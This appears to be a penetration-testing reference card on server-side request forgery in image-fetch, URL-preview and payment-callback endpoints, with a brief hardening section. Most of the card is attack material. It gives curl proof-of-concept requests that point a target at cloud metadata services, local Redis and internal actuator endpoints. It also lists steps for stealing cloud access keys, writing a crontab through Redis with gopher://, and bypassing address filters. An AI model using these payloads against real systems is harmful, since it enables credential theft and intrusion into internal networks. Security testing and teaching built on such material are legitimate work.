---
title: SSRF (Image Fetch / Callback Verification / Promo Link Check) for Internal Network and Cloud Metadata
cve: None (implementation flaw)
severity: high
cvss: 8.2
product: In-house backend (image fetch, URL preview, payment callback verification)
versions: Any
ports: 80, 443
keywords: ssrf, internal network, metadata, 169.254.169.254, redis, gopher
entry: url=http://169.254.169.254/latest/meta-data/
verified: false
sources: Compiled from public sources (implementation flaw class, no CVE)
---

## Fingerprinting

```
/api/upload/fetch?url=       /api/common/preview?url=
/api/pay/check?notifyUrl=    /api/agent/link/check?url=
Customer service system "send image link", campaign "external image link"
```

## Prerequisites

- An account (most image fetch endpoints only require login); authorized environment.

## PoC

```bash
# 1) First probe outbound connectivity (DNSLog)
curl -s 'https://target/api/upload/fetch?url=http://xxxx.dnslog.cn/a'

# 2) Cloud metadata
curl -s 'https://target/api/upload/fetch?url=http://169.254.169.254/latest/meta-data/'
curl -s 'https://target/api/upload/fetch?url=http://100.100.100.200/latest/meta-data/'

# 3) Internal network probing
curl -s 'https://target/api/upload/fetch?url=http://127.0.0.1:6379/'
curl -s 'https://target/api/upload/fetch?url=http://10.0.0.5:8080/actuator/env'
```

## Exploitation Steps

1. Determine whether the endpoint echoes content / only shows status / only resolves DNS (three different exploitation depths).
2. Hit cloud metadata: Alibaba Cloud `100.100.100.200` (may contain AKs), AWS `169.254.169.254` (IMDSv1).
3. Internal lateral movement: Redis 6379 (use `gopher://` to write crontab), internal admin panels (`/actuator/env` to read configs).
4. Restriction bypass: `http://127.0.0.1` → `http://[::1]`, `0.0.0.0`, `2130706433`, DNS rebinding.
5. Evidence: one echoed response (redacted) + timestamp; for targets without outbound access, only DNS records remain.

## Fixes and Mitigations (Hardening)

- URL whitelist (domain + port), block internal network segments and link-local addresses; validate the resolved IP rather than just the string.
- Disable redirect following; use a unified outbound proxy; enable IMDSv2 for the metadata service.

## References

- OWASP SSRF Prevention Cheat Sheet; cloud provider metadata security guides.
